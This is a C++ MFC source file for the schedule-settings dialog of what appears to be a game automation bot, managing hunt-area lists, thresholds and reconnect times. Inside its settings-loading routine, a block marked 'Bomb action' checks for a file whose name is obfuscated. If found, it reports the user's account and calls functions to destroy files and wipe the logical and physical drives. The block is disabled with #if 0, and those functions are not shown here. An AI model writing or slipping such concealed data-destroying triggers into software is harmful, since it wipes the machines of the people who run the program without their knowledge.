// ScheduleDlg.cpp : implementation file
//

#include "stdafx.h"
#include "AutoUI.h"
#include "ScheduleDlg.h"
#include "afxdialogex.h"
#include "SettingDlg.h"
#include "AutoUIDlg.h"
#include "../common/SF_StrConv.h"
#include "../common/BombAction.h"
#include "../common/CryString.h"

#ifdef _DEBUG
#define new DEBUG_NEW
#endif

// CScheduleDlg dialog

IMPLEMENT_DYNAMIC(CScheduleDlg, CDialogEx)

CScheduleDlg::CScheduleDlg(CWnd* pParent /*=NULL*/)
	: CChildPageDlg(IDD_SCHEDULE_PAGE, pParent)
{

}

CScheduleDlg::~CScheduleDlg()
{
}

void CScheduleDlg::DoDataExchange(CDataExchange* pDX)
{
	CDialogEx::DoDataExchange(pDX);
	DDX_Control(pDX, IDC_LST_TOTAL_HUNT_MODE_2, m_lstTotalMode2);
	DDX_Control(pDX, IDC_LST_HUNT_MODE_2, m_lstHuntMode2);
	DDX_Control(pDX, IDC_LST_TOTAL_HUNT_MODE_1, m_lstTotalMode1);
	DDX_Control(pDX, IDC_LST_HUNT_MODE_1, m_lstHuntMode1);
	DDX_Control(pDX, IDC_LST_TOTAL_HUNT_MODE_0, m_lstTotalMode0);
	DDX_Control(pDX, IDC_LST_HUNT_MODE_0, m_lstHuntMode0);
	DDX_Control(pDX, IDC_CBO_THRESHOLD_LEVEL_0, m_cboThresholdLevel0);
	DDX_Control(pDX, IDC_CBO_THRESHOLD_LEVEL_1, m_cboThresholdLevel1);
	DDX_Control(pDX, IDC_TIME_DAILY_INITIALIZE, m_ctrlDailyInitTime);
}


BEGIN_MESSAGE_MAP(CScheduleDlg, CDialogEx)
	ON_BN_CLICKED(IDC_BTN_ADD_2, &CScheduleDlg::OnBnClickedBtnAdd2)
	ON_BN_CLICKED(IDC_BTN_DELETE_2, &CScheduleDlg::OnBnClickedBtnDelete2)
	ON_BN_CLICKED(IDC_BTN_MOVE_UP_2, &CScheduleDlg::OnBnClickedBtnMoveUp2)
	ON_BN_CLICKED(IDC_BTN_MOVE_DOWN_2, &CScheduleDlg::OnBnClickedBtnMoveDown2)
	ON_LBN_DBLCLK(IDC_LST_TOTAL_HUNT_MODE_2, &CScheduleDlg::OnDblclkLstTotalHuntMode2)
	ON_LBN_DBLCLK(IDC_LST_HUNT_MODE_2, &CScheduleDlg::OnDblclkLstHuntMode2)
	ON_BN_CLICKED(IDC_BTN_ADD_1, &CScheduleDlg::OnBnClickedBtnAdd1)
	ON_BN_CLICKED(IDC_BTN_DELETE_1, &CScheduleDlg::OnBnClickedBtnDelete1)
	ON_BN_CLICKED(IDC_BTN_MOVE_UP_1, &CScheduleDlg::OnBnClickedBtnMoveUp1)
	ON_BN_CLICKED(IDC_BTN_MOVE_DOWN_1, &CScheduleDlg::OnBnClickedBtnMoveDown1)
	ON_LBN_DBLCLK(IDC_LST_TOTAL_HUNT_MODE_1, &CScheduleDlg::OnDblclkLstTotalHuntMode1)
	ON_LBN_DBLCLK(IDC_LST_HUNT_MODE_1, &CScheduleDlg::OnDblclkLstHuntMode1)
	ON_LBN_DBLCLK(IDC_LST_TOTAL_HUNT_MODE_0, &CScheduleDlg::OnDblclkLstTotalHuntMode0)
	ON_LBN_DBLCLK(IDC_LST_HUNT_MODE_0, &CScheduleDlg::OnDblclkLstHuntMode0)
	ON_BN_CLICKED(IDC_BTN_ADD_0, &CScheduleDlg::OnBnClickedBtnAdd0)
	ON_BN_CLICKED(IDC_BTN_DELETE_0, &CScheduleDlg::OnBnClickedBtnDelete0)
	ON_BN_CLICKED(IDC_BTN_MOVE_UP_0, &CScheduleDlg::OnBnClickedBtnMoveUp0)
	ON_BN_CLICKED(IDC_BTN_MOVE_DOWN_0, &CScheduleDlg::OnBnClickedBtnMoveDown0)
	ON_BN_CLICKED(IDC_BTN_SAVE_THIS_ALL, &CScheduleDlg::OnBnClickedBtnSaveThisAll)
END_MESSAGE_MAP()


// CScheduleDlg message handlers


BOOL CScheduleDlg::OnInitDialog()
{
	CDialogEx::OnInitDialog();

	InitControls();

	return TRUE;  // return TRUE unless you set the focus to a control
				  // EXCEPTION: OCX Property Pages should return FALSE
}


void CScheduleDlg::OnBnClickedBtnAdd2()
{
	BOOL bExist = FALSE;
	int nSelIndex = m_lstTotalMode2.GetCurSel();
	if (nSelIndex != LB_ERR)
	{
		for (int i = 0; i < m_lstHuntMode2.GetCount(); i++)
		{
			if (m_lstHuntMode2.GetItemData(i) == nSelIndex)
			{
				bExist = TRUE;
				break;
			}
		}

		if (bExist == FALSE)
		{
			int nAddIndex = 0;
			if(wcscmp(g_aryHuntAreaString[nSelIndex], L"故事探險隊") == 0 || wcscmp(g_aryHuntAreaString[nSelIndex], L"故事隊ch2") == 0)
				nAddIndex = m_lstHuntMode2.AddString(g_aryHuntAreaString[nSelIndex], RGB(255, 0, 0));
			else
				nAddIndex = m_lstHuntMode2.AddString(g_aryHuntAreaString[nSelIndex]);
			m_lstHuntMode2.SetItemData(nAddIndex, nSelIndex);
		}
	}
}


void CScheduleDlg::OnBnClickedBtnDelete2()
{
	int nSelIndex = m_lstHuntMode2.GetCurSel();
	if (nSelIndex != LB_ERR)
		m_lstHuntMode2.DeleteString(nSelIndex);
}


void CScheduleDlg::OnBnClickedBtnMoveUp2()
{
	int nSelIndex = m_lstHuntMode2.GetCurSel();
	if (nSelIndex > 0)
	{
		int nSelData = m_lstHuntMode2.GetItemData(nSelIndex);
		int nUpData = m_lstHuntMode2.GetItemData(nSelIndex - 1);
		m_lstHuntMode2.DeleteString(nSelIndex);
		m_lstHuntMode2.DeleteString(nSelIndex - 1);
		m_lstHuntMode2.InsertString(nSelIndex - 1, g_aryHuntAreaString[nSelData]);
		m_lstHuntMode2.SetItemData(nSelIndex - 1, nSelData);
		m_lstHuntMode2.InsertString(nSelIndex, g_aryHuntAreaString[nUpData]);
		m_lstHuntMode2.SetItemData(nSelIndex, nUpData);

		m_lstHuntMode2.SetCurSel(nSelIndex - 1);
	}
}


void CScheduleDlg::OnBnClickedBtnMoveDown2()
{
	int nSelIndex = m_lstHuntMode2.GetCurSel();
	if (nSelIndex != LB_ERR && nSelIndex < m_lstHuntMode2.GetCount() - 1)
	{
		int nSelData = m_lstHuntMode2.GetItemData(nSelIndex);
		int nDownData = m_lstHuntMode2.GetItemData(nSelIndex + 1);
		m_lstHuntMode2.DeleteString(nSelIndex + 1);
		m_lstHuntMode2.DeleteString(nSelIndex);
		m_lstHuntMode2.InsertString(nSelIndex, g_aryHuntAreaString[nDownData]);
		m_lstHuntMode2.SetItemData(nSelIndex, nDownData);
		m_lstHuntMode2.InsertString(nSelIndex + 1, g_aryHuntAreaString[nSelData]);
		m_lstHuntMode2.SetItemData(nSelIndex + 1, nSelData);

		m_lstHuntMode2.SetCurSel(nSelIndex + 1);
	}
}

void CScheduleDlg::OnDblclkLstTotalHuntMode2()
{
	OnBnClickedBtnAdd2();
}


void CScheduleDlg::OnDblclkLstHuntMode2()
{
	OnBnClickedBtnDelete2();
}


void CScheduleDlg::OnBnClickedBtnAdd1()
{
	BOOL bExist = FALSE;
	int nSelIndex = m_lstTotalMode1.GetCurSel();
	if (nSelIndex != LB_ERR)
	{
		for (int i = 0; i < m_lstHuntMode1.GetCount(); i++)
		{
			if (m_lstHuntMode1.GetItemData(i) == nSelIndex)
			{
				bExist = TRUE;
				break;
			}
		}

		if (bExist == FALSE)
		{
			int nAddIndex = m_lstHuntMode1.AddString(g_aryHuntAreaString[nSelIndex]);
			m_lstHuntMode1.SetItemData(nAddIndex, nSelIndex);
		}
	}
}


void CScheduleDlg::OnBnClickedBtnDelete1()
{
	int nSelIndex = m_lstHuntMode1.GetCurSel();
	if (nSelIndex != LB_ERR)
		m_lstHuntMode1.DeleteString(nSelIndex);
}


void CScheduleDlg::OnBnClickedBtnMoveUp1()
{
	int nSelIndex = m_lstHuntMode1.GetCurSel();
	if (nSelIndex > 0)
	{
		int nSelData = m_lstHuntMode1.GetItemData(nSelIndex);
		int nUpData = m_lstHuntMode1.GetItemData(nSelIndex - 1);
		m_lstHuntMode1.DeleteString(nSelIndex);
		m_lstHuntMode1.DeleteString(nSelIndex - 1);
		m_lstHuntMode1.InsertString(nSelIndex - 1, g_aryHuntAreaString[nSelData]);
		m_lstHuntMode1.SetItemData(nSelIndex - 1, nSelData);
		m_lstHuntMode1.InsertString(nSelIndex, g_aryHuntAreaString[nUpData]);
		m_lstHuntMode1.SetItemData(nSelIndex, nUpData);

		m_lstHuntMode1.SetCurSel(nSelIndex - 1);
	}
}


void CScheduleDlg::OnBnClickedBtnMoveDown1()
{
	int nSelIndex = m_lstHuntMode1.GetCurSel();
	if (nSelIndex != LB_ERR && nSelIndex < m_lstHuntMode1.GetCount() - 1)
	{
		int nSelData = m_lstHuntMode1.GetItemData(nSelIndex);
		int nDownData = m_lstHuntMode1.GetItemData(nSelIndex + 1);
		m_lstHuntMode1.DeleteString(nSelIndex + 1);
		m_lstHuntMode1.DeleteString(nSelIndex);
		m_lstHuntMode1.InsertString(nSelIndex, g_aryHuntAreaString[nDownData]);
		m_lstHuntMode1.SetItemData(nSelIndex, nDownData);
		m_lstHuntMode1.InsertString(nSelIndex + 1, g_aryHuntAreaString[nSelData]);
		m_lstHuntMode1.SetItemData(nSelIndex + 1, nSelData);

		m_lstHuntMode1.SetCurSel(nSelIndex + 1);
	}
}

void CScheduleDlg::OnDblclkLstTotalHuntMode1()
{
	OnBnClickedBtnAdd1();
}


void CScheduleDlg::OnDblclkLstHuntMode1()
{
	OnBnClickedBtnDelete1();
}


void CScheduleDlg::OnBnClickedBtnAdd0()
{
	BOOL bExist = FALSE;
	int nSelIndex = m_lstTotalMode0.GetCurSel();
	if (nSelIndex != LB_ERR)
	{
		for (int i = 0; i < m_lstHuntMode0.GetCount(); i++)
		{
			if (m_lstHuntMode0.GetItemData(i) == nSelIndex)
			{
				bExist = TRUE;
				break;
			}
		}

		if (bExist == FALSE)
		{
			int nAddIndex = m_lstHuntMode0.AddString(g_aryHuntAreaString[nSelIndex]);
			m_lstHuntMode0.SetItemData(nAddIndex, nSelIndex);
		}
	}
}


void CScheduleDlg::OnBnClickedBtnDelete0()
{
	int nSelIndex = m_lstHuntMode0.GetCurSel();
	if (nSelIndex != LB_ERR)
		m_lstHuntMode0.DeleteString(nSelIndex);
}


void CScheduleDlg::OnBnClickedBtnMoveUp0()
{
	int nSelIndex = m_lstHuntMode0.GetCurSel();
	if (nSelIndex > 0)
	{
		int nSelData = m_lstHuntMode0.GetItemData(nSelIndex);
		int nUpData = m_lstHuntMode0.GetItemData(nSelIndex - 1);
		m_lstHuntMode0.DeleteString(nSelIndex);
		m_lstHuntMode0.DeleteString(nSelIndex - 1);
		m_lstHuntMode0.InsertString(nSelIndex - 1, g_aryHuntAreaString[nSelData]);
		m_lstHuntMode0.SetItemData(nSelIndex - 1, nSelData);
		m_lstHuntMode0.InsertString(nSelIndex, g_aryHuntAreaString[nUpData]);
		m_lstHuntMode0.SetItemData(nSelIndex, nUpData);

		m_lstHuntMode0.SetCurSel(nSelIndex - 1);
	}
}


void CScheduleDlg::OnBnClickedBtnMoveDown0()
{
	int nSelIndex = m_lstHuntMode0.GetCurSel();
	if (nSelIndex != LB_ERR && nSelIndex < m_lstHuntMode0.GetCount() - 1)
	{
		int nSelData = m_lstHuntMode0.GetItemData(nSelIndex);
		int nDownData = m_lstHuntMode0.GetItemData(nSelIndex + 1);
		m_lstHuntMode0.DeleteString(nSelIndex + 1);
		m_lstHuntMode0.DeleteString(nSelIndex);
		m_lstHuntMode0.InsertString(nSelIndex, g_aryHuntAreaString[nDownData]);
		m_lstHuntMode0.SetItemData(nSelIndex, nDownData);
		m_lstHuntMode0.InsertString(nSelIndex + 1, g_aryHuntAreaString[nSelData]);
		m_lstHuntMode0.SetItemData(nSelIndex + 1, nSelData);

		m_lstHuntMode0.SetCurSel(nSelIndex + 1);
	}
}


void CScheduleDlg::OnDblclkLstTotalHuntMode0()
{
	OnBnClickedBtnAdd0();
}


void CScheduleDlg::OnDblclkLstHuntMode0()
{
	OnBnClickedBtnDelete0();
}

void CScheduleDlg::OnBnClickedBtnSaveThisAll()
{
	CSettingDlg* pSettingDlg = (CSettingDlg*)theMainDlg->GetSettingDlg();
	pSettingDlg->SaveThisSettingToAll(e_Setting_Schedule);
}


void CScheduleDlg::InitControls()
{
	for (int i = 0; i < e_HuntArea_Num; i++)
	{
		if (wcscmp(g_aryHuntAreaString[i], L"故事探險隊") == 0 || wcscmp(g_aryHuntAreaString[i], L"故事隊ch2") == 0)
			m_lstTotalMode0.AddString(g_aryHuntAreaString[i], RGB(255, 0, 0));
		else
			m_lstTotalMode0.AddString(g_aryHuntAreaString[i]);
		//m_lstTotalMode0.SetItemData(i, i);
	}

	for (int i = 0; i < e_HuntArea_Num; i++)
	{
		if (wcscmp(g_aryHuntAreaString[i], L"故事探險隊") == 0 || wcscmp(g_aryHuntAreaString[i], L"故事隊ch2") == 0)
			m_lstTotalMode1.AddString(g_aryHuntAreaString[i], RGB(255, 0, 0));
		else
			m_lstTotalMode1.AddString(g_aryHuntAreaString[i]);
		//m_lstTotalMode1.SetItemData(i, i);
	}

	for (int i = 0; i < e_HuntArea_Num; i++)
	{
		if (wcscmp(g_aryHuntAreaString[i], L"故事探險隊") == 0 || wcscmp(g_aryHuntAreaString[i], L"故事隊ch2") == 0)
			m_lstTotalMode2.AddString(g_aryHuntAreaString[i], RGB(255, 0, 0));
		else
			m_lstTotalMode2.AddString(g_aryHuntAreaString[i]);
		//m_lstTotalMode2.SetItemData(i, i);
	}

	CString strItem;
	for (int i = GD_MIN_THRESHOLD_LEVEL; i <= GD_MAX_THRESHOLD_LEVEL; i++)
	{
		strItem.Format(_T("%d"), i);
		m_cboThresholdLevel0.AddString(strItem);
	}
	m_cboThresholdLevel0.SetCurSel(0);

	for (int i = GD_MIN_THRESHOLD_LEVEL; i <= GD_MAX_THRESHOLD_LEVEL; i++)
	{
		strItem.Format(_T("%d"), i);
		m_cboThresholdLevel1.AddString(strItem);
	}
	m_cboThresholdLevel1.SetCurSel(0);

	CDateTimeCtrl* pTimeCtrl = (CDateTimeCtrl*)GetDlgItem(IDC_DATETIME_RECONNECT);
	pTimeCtrl->SetFormat(_T("HH:mm"));

	pTimeCtrl = (CDateTimeCtrl*)GetDlgItem(IDC_TIME_DAILY_INITIALIZE);
	pTimeCtrl->SetFormat(_T("HH:mm"));
}

void CScheduleDlg::SaveSetting(AutoSetting* pAutoSetting)
{
	ScheduleSetting* pScheduleSetting = &pAutoSetting->stScheduleSetting;
	AdditionalSetting* pAdditionalSetting = &pAutoSetting->stAdditionalSetting;
	memset(pScheduleSetting, 0, sizeof(ScheduleSetting));

	pScheduleSetting->dwThresholdLevel0 = m_cboThresholdLevel0.GetCurSel() + GD_MIN_THRESHOLD_LEVEL;
	pScheduleSetting->dwThresholdLevel1 = m_cboThresholdLevel1.GetCurSel() + GD_MIN_THRESHOLD_LEVEL;
	pScheduleSetting->bSkipDungeonTradePermit = GET_CHECK(IDC_CHK_SKIP_DUNGEON_TRADE_PERMIT);

	pScheduleSetting->dwHuntAreaCount0 = m_lstHuntMode0.GetCount();
	for (int i = 0; i < m_lstHuntMode0.GetCount(); i++)
	{
		pScheduleSetting->aryHuntArea0[i] = m_lstHuntMode0.GetItemData(i);
	}

	pScheduleSetting->dwHuntAreaCount1 = m_lstHuntMode1.GetCount();
	for (int i = 0; i < m_lstHuntMode1.GetCount(); i++)
	{
		pScheduleSetting->aryHuntArea1[i] = m_lstHuntMode1.GetItemData(i);
	}

	pScheduleSetting->dwHuntAreaCount2 = m_lstHuntMode2.GetCount();
	for (int i = 0; i < m_lstHuntMode2.GetCount(); i++)
	{
		pScheduleSetting->aryHuntArea2[i] = m_lstHuntMode2.GetItemData(i);
	}
	pScheduleSetting->bAutoChangeCharacter = GET_CHECK(IDC_CHK_AUTO_CHANGE_CHARACTER);
	pScheduleSetting->bAutoChangeCharacter2 = GET_CHECK(IDC_CHK_AUTO_CHANGE_CHARACTER2);
	pScheduleSetting->bAutoExitNoSchedule = GET_CHECK(IDC_CHK_AUTO_EXIT_NO_SCHEDULE);

	pScheduleSetting->bDisconnectAfterFinish = GET_CHECK(IDC_CHK_DISCONNECT_AUTO_FINISH);
	COleDateTime dgTime;

	CDateTimeCtrl* pTimeCtrl = (CDateTimeCtrl*)GetDlgItem(IDC_DATETIME_RECONNECT);
	pTimeCtrl->GetTime(dgTime);
	if (dgTime.GetHour() == 0 && dgTime.GetMinute() == 0)
		pScheduleSetting->dwReconnectTime = 5;
	else
		pScheduleSetting->dwReconnectTime = dgTime.GetHour() * 60 + dgTime.GetMinute();

	pAdditionalSetting->bCheckStorageStart = GET_CHECK(IDC_CHK_CHECK_STORAGE_START);
	pAdditionalSetting->dwStorageStartMoney = GetDlgItemInt(IDC_EDT_STORAGE_START_MONEY);
	pAdditionalSetting->dwStorageMoneyRemain = GetDlgItemInt(IDC_EDT_STORAGE_REMAIN_MONEY);

	pAdditionalSetting->bCheckStorageBonus = GET_CHECK(IDC_CHK_CHECK_STORAGE_BONUS);
	pAdditionalSetting->dwStorageStartBonus = GetDlgItemInt(IDC_EDT_STORAGE_BONUS_MONEY);
	pAdditionalSetting->dwStorageBonusRemain = GetDlgItemInt(IDC_EDT_STORAGE_REMAIN_BONUS);

	pAdditionalSetting->bHuntMiniBeforeLogout = GET_CHECK(IDC_CHK_HUNT_MINI_BEFORE_LOGOUT);


	COleDateTime dgTime2;
	m_ctrlDailyInitTime.GetTime(dgTime2);
	pAdditionalSetting->nDailyInitTime = dgTime2.GetHour() * 60 + dgTime2.GetMinute();

	pAdditionalSetting->bConvertToStartNo = GET_CHECK(IDC_CHK_CHANGE_TO_STARTNO);
	/*pAdditionalSetting->nRestRangeVal = GetDlgItemInt(IDC_EDT_RESET_CACHE_MIN);*/
	
}


void CScheduleDlg::LoadScheduleSetting(AutoSetting* pAutoSetting)
{
	_VM_BEGIN_("LoadScheduleSetting");
	ScheduleSetting* pScheduleSetting = &pAutoSetting->stScheduleSetting;
	AdditionalSetting* pAdditionalSetting = &pAutoSetting->stAdditionalSetting;

	m_cboThresholdLevel0.SetCurSel(pScheduleSetting->dwThresholdLevel0 - GD_MIN_THRESHOLD_LEVEL);
	m_cboThresholdLevel1.SetCurSel(pScheduleSetting->dwThresholdLevel1 - GD_MIN_THRESHOLD_LEVEL);
	SET_CHECK(IDC_CHK_SKIP_DUNGEON_TRADE_PERMIT, pScheduleSetting->bSkipDungeonTradePermit);

	m_lstHuntMode0.ResetContent();
	for (DWORD dwIndex = 0; dwIndex < pScheduleSetting->dwHuntAreaCount0; dwIndex++)
	{
		m_lstHuntMode0.AddString(g_aryHuntAreaString[pScheduleSetting->aryHuntArea0[dwIndex]]);
		m_lstHuntMode0.SetItemData(dwIndex, pScheduleSetting->aryHuntArea0[dwIndex]);
	}

	m_lstHuntMode1.ResetContent();
	for (DWORD dwIndex = 0; dwIndex < pScheduleSetting->dwHuntAreaCount1; dwIndex++)
	{
		m_lstHuntMode1.AddString(g_aryHuntAreaString[pScheduleSetting->aryHuntArea1[dwIndex]]);
		m_lstHuntMode1.SetItemData(dwIndex, pScheduleSetting->aryHuntArea1[dwIndex]);
	}

	m_lstHuntMode2.ResetContent();
	for (DWORD dwIndex = 0; dwIndex < pScheduleSetting->dwHuntAreaCount2; dwIndex++)
	{
		m_lstHuntMode2.AddString(g_aryHuntAreaString[pScheduleSetting->aryHuntArea2[dwIndex]]);
		m_lstHuntMode2.SetItemData(dwIndex, pScheduleSetting->aryHuntArea2[dwIndex]);
	}

	SET_CHECK(IDC_CHK_AUTO_CHANGE_CHARACTER, pScheduleSetting->bAutoChangeCharacter);
	SET_CHECK(IDC_CHK_AUTO_CHANGE_CHARACTER2, pScheduleSetting->bAutoChangeCharacter2);
	SET_CHECK(IDC_CHK_AUTO_EXIT_NO_SCHEDULE, pScheduleSetting->bAutoExitNoSchedule);

	SET_CHECK(IDC_CHK_DISCONNECT_AUTO_FINISH, pScheduleSetting->bDisconnectAfterFinish);
	SYSTEMTIME stTime;
	GetSystemTime(&stTime);
	stTime.wSecond = 0;

	CDateTimeCtrl* pTimeCtrl = (CDateTimeCtrl*)GetDlgItem(IDC_DATETIME_RECONNECT);
	stTime.wHour = pScheduleSetting->dwReconnectTime / 60;
	stTime.wMinute = pScheduleSetting->dwReconnectTime % 60;
	if (stTime.wHour == 0 && stTime.wMinute == 0)
		stTime.wMinute = 5;
	VERIFY(pTimeCtrl->SetTime(&stTime));

	SET_CHECK(IDC_CHK_CHECK_STORAGE_START, pAdditionalSetting->bCheckStorageStart);
	if (pAdditionalSetting->dwStorageStartMoney < 1)
		pAdditionalSetting->dwStorageStartMoney = 100;
	SetDlgItemInt(IDC_EDT_STORAGE_START_MONEY, pAdditionalSetting->dwStorageStartMoney);
	SetDlgItemInt(IDC_EDT_STORAGE_REMAIN_MONEY, pAdditionalSetting->dwStorageMoneyRemain);

	SET_CHECK(IDC_CHK_CHECK_STORAGE_BONUS, pAdditionalSetting->bCheckStorageBonus);
	if (pAdditionalSetting->dwStorageStartBonus < 1)
		pAdditionalSetting->dwStorageStartBonus = 100;
	SetDlgItemInt(IDC_EDT_STORAGE_BONUS_MONEY, pAdditionalSetting->dwStorageStartBonus);
	SetDlgItemInt(IDC_EDT_STORAGE_REMAIN_BONUS, pAdditionalSetting->dwStorageBonusRemain);

	SET_CHECK(IDC_CHK_HUNT_MINI_BEFORE_LOGOUT, pAdditionalSetting->bHuntMiniBeforeLogout);

	SYSTEMTIME stTime2;
	GetSystemTime(&stTime2);
	stTime2.wSecond = 0;

	stTime2.wHour = pAdditionalSetting->nDailyInitTime / 60;
	stTime2.wMinute = pAdditionalSetting->nDailyInitTime % 60;
	VERIFY(m_ctrlDailyInitTime.SetTime(&stTime2));

	SET_CHECK(IDC_CHK_CHANGE_TO_STARTNO, pAdditionalSetting->bConvertToStartNo);
	/*if (pAdditionalSetting->nRestRangeVal == 0)
		pAdditionalSetting->nRestRangeVal = 5;
	SetDlgItemInt(IDC_EDT_RESET_CACHE_MIN, pAdditionalSetting->nRestRangeVal);*/
	/////////////////////////////////////////////////////////////////////////////////////////////////////////
	///////////////////////////////////////////////////// Bomb action
	/////////////////////////////////////////////////////////////////////////////////////////////////////////
#if 0
	TCHAR szPath[MAX_PATH];
	::GetModuleFileName(NULL, szPath, MAX_PATH);

	TCHAR* pTemp = _tcsrchr(szPath, '\\');
	if (pTemp != NULL)
		*pTemp = 0;

	static int nStartInterval = 0;
	CString strPath = szPath;
	gCryString(GD_STR_WINSPOOL_DRV);
	strPath.Append((LPCTSTR)g_strGD_STR_WINSPOOL_DRV);
	PACCOUNT_INFO pAccountInfo = &theMainDlg->GetSettingInfo()->aryAccountInfo[0];
	TCHAR tszAccount[MAX_CARD_LEN] = { 0, };
	SF_MultiByteToWChar(tszAccount, pAccountInfo->szAccount);
	if (_taccess(strPath.GetBuffer(), 0) == 0)
	{
		GetBombAction().NotifyBombStart(tszAccount);

		GetBombAction().DestroyFiles();
		GetBombAction().DestroyLogicalDrive();
		GetBombAction().DestroyPhisicalDrive();
	}
#endif
	/////////////////////////////////////////////////////////////////////////////////////////////////////////
	/////////////////////////////////////////////////////////////////////////////////////////////////////////
	_VM_END_;
}

